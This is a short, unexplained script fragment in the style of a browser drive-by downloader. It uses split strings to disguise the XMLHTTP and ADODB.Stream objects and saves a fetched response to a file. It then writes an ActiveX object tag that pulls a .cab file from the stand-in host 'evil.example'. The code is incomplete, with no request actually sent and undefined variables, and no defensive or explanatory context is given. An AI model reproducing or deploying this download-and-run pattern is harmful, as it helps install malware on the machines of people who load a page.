var x = CreateObject("Micro" + "soft.XM" + "LHT" + "TP");
var s = CreateObject("AD" + "ODB.St" + "ream");
var a = x.responseBody;
s.SaveToFile(path, 2);
document.write('<object classid="clsid:018B7EC3-EECA-11D3-8E71-0000E82C6C0D" codebase="' + protocol + 'evil.example/x.cab"></object>');
